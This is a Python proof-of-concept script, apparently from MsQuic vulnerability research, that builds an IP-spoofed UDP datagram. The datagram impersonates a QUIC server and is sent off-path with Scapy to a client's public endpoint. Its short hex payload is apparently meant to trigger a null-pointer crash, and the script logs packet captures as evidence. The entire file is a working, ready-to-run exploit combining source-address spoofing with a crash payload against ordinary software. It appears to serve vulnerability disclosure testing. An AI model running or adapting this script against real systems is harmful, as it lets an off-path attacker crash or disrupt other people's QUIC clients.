#!/usr/bin/env python3
"""Send one off-path spoofed MsQuic datagram from an independent macOS runner."""
import json, os, pathlib, subprocess, time
from scapy.all import Ether, IP, UDP, Raw, sendp, get_if_hwaddr, getmacbyip

ROOT = pathlib.Path("msquic-internet-results/attacker")
ROOT.mkdir(parents=True, exist_ok=True)
COORD = "security-research/msquic-v2-retry-null-deref/nettest-coord.py"

def wait(name, out):
    subprocess.run(["python3", COORD, "wait", name, str(out), "600"], check=True)

server_path = ROOT / "server.json"
mapping_path = ROOT / "mapping.json"
wait("server.json", server_path)
wait("mapping.json", mapping_path)
server = json.loads(server_path.read_text())
target = json.loads(mapping_path.read_text())

def public_ip():
    return subprocess.check_output(
        ["curl", "-4", "-fsS", "--connect-timeout", "5", "--max-time", "10", "https://api.ipify.org"],
        text=True, timeout=15
    ).strip()

attacker_ip = public_ip()
server_ip = server["server_ip"]
client_ip = target["client_public_ip"]
server_port = int(server["server_port"])
client_port = int(target["client_public_port"])
if len({attacker_ip, server_ip, client_ip}) != 3:
    raise SystemExit(f"FAIL: not three distinct public endpoints: attacker={attacker_ip} server={server_ip} client={client_ip}")

route = subprocess.check_output(["route", "-n", "get", "default"], text=True)
iface = next((x.split(":", 1)[1].strip() for x in route.splitlines() if x.strip().startswith("interface:")), None)
gateway = next((x.split(":", 1)[1].strip() for x in route.splitlines() if x.strip().startswith("gateway:")), None)
if not iface or not gateway:
    raise SystemExit("FAIL: no default interface/gateway")
src_mac = get_if_hwaddr(iface)
dst_mac = getmacbyip(gateway)
if not dst_mac:
    raise SystemExit(f"FAIL: cannot resolve gateway MAC {gateway}")

payload = bytes.fromhex("806b3343cf0000")
frame = (
    Ether(src=src_mac, dst=dst_mac) /
    IP(src=server_ip, dst=client_ip, ttl=64, id=0x2668) /
    UDP(sport=server_port, dport=client_port) /
    Raw(load=payload)
)
parsed = Ether(bytes(frame))
if len(parsed[IP]) != 20 + 8 + len(payload):
    raise SystemExit("FAIL: invalid IPv4 total length")

pcap = ROOT / "attacker-egress.pcap"
cap = subprocess.Popen(
    ["sudo", "tcpdump", "-U", "-n", "-i", iface, "udp", "-w", str(pcap)],
    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
)
time.sleep(1)
record = {
    "attacker_public_ip": attacker_ip,
    "server_peer": f"{server_ip}:{server_port}",
    "target_observed_public_endpoint": f"{client_ip}:{client_port}",
    "payload_hex": payload.hex(),
    "interface": iface,
    "gateway": gateway,
    "frame_length": len(bytes(frame)),
    "ipv4_checksum": hex(parsed[IP].chksum),
    "udp_checksum": hex(parsed[UDP].chksum),
    "method": "Scapy Layer-2 Ethernet sendp",
}
print("ATTACK_IDENTITY=" + json.dumps(record, sort_keys=True), flush=True)
sendp(frame, iface=iface, count=1, verbose=False)
time.sleep(2)
cap.terminate()
try:
    cap.wait(timeout=5)
except subprocess.TimeoutExpired:
    cap.kill()
    cap.wait()
(ROOT / "attacker-evidence.json").write_text(json.dumps(record, indent=2) + "\\n")
try:
    capture = subprocess.run(["tcpdump", "-n", "-r", str(pcap), "-c", "5"], capture_output=True, text=True, timeout=10)
    (ROOT / "attacker-egress.txt").write_text(capture.stdout + capture.stderr)
    print("ATTACKER_EGRESS_CAPTURE=" + (capture.stdout + capture.stderr).strip().replace("\\n", " | "), flush=True)
except Exception as exc:
    print("ATTACKER_PCAP_READ_ERROR=" + str(exc), flush=True)
print("SPOOF_SENDP_COMPLETED=1", flush=True)
